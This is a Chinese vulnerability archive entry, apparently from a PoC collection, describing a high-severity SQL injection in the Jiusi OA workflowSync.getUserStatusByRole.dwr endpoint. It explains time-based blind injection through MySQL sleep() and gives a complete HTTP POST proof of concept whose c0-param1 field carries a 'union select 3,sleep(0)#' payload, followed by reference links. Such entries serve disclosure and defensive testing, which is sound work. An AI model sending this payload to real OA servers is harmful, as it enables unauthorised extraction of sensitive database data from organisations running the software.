---
title: 九思OA /jsoa/workflow/dwr/exec/workflowSync.getUserStatusByRole.dwr SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 九思
product: 九思OA
published: '2025-12-19'
poc: Public
language: http
source: https://gobysec.net/updates#Jiusi
biupoc_url: https://poc.biu.life/ti/vdGDiQD1CeqiLACs1K680bEnwcnYah0p8UZxfJwuoeSJ71Ju59rMSLF1Ksu8qyRHnKPAeJNVzt3TXKmOZD2PQ6YwZpqXCZhgNmlZY56z7yr0OAKGD3iIiaeIwuT1C-0_shgfsptKNg
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E7%B3%BB%E7%BB%9FworkflowSync.getUserStatusByRole.dwr%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/3457221.html
- https://cn-sec.com/archives/3513510.html
- https://www.aqtd.com/nd.jsp?id=7928
- https://cn-sec.com/archives/3478927.html
- https://blog.csdn.net/m0_46381222/article/details/143961484
---

# 九思OA /jsoa/workflow/dwr/exec/workflowSync.getUserStatusByRole.dwr SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vdGDiQD1CeqiLACs1K680bEnwcnYah0p8UZxfJwuoeSJ71Ju59rMSLF1Ksu8qyRHnKPAeJNVzt3TXKmOZD2PQ6YwZpqXCZhgNmlZY56z7yr0OAKGD3iIiaeIwuT1C-0_shgfsptKNg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：九思OA
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

九思OA中的/jsoa/workflow/dwr/exec/workflowSync.getUserStatusByRole.dwr接口存在SQL注入漏洞，该接口用于获取角色对应的用户状态信息，由于未对传入的参数进行严格的输入校验和参数化处理，攻击者可构造恶意SQL语句片段注入到请求参数中，利用MySQL的sleep函数实现时间盲注，窃取数据库敏感数据。

## PoC

```http
POST /jsoa/workflow/dwr/exec/workflowSync.getUserStatusByRole.dwr HTTP/1.1
Host: 
Content-Type: text/plain

callCount=1
c0-scriptName=workflowSync
c0-methodName=getUserStatusByRole
c0-id=9324_1732196948390
c0-param0=string:1111
c0-param1=string:1111 union select 3,sleep(0)#
xml=true
```

独立文件：[`pocs/2025/2025_九思oa-jsoa-workflow-dwr-exec-workflowsync-getuserstatusbyrole-dwr-sql-注入漏洞.http`](../../pocs/2025/2025_九思oa-jsoa-workflow-dwr-exec-workflowsync-getuserstatusbyrole-dwr-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Jiusi
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E7%B3%BB%E7%BB%9FworkflowSync.getUserStatusByRole.dwr%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/3457221.html
- https://cn-sec.com/archives/3513510.html
- https://www.aqtd.com/nd.jsp?id=7928
- https://cn-sec.com/archives/3478927.html
- https://blog.csdn.net/m0_46381222/article/details/143961484
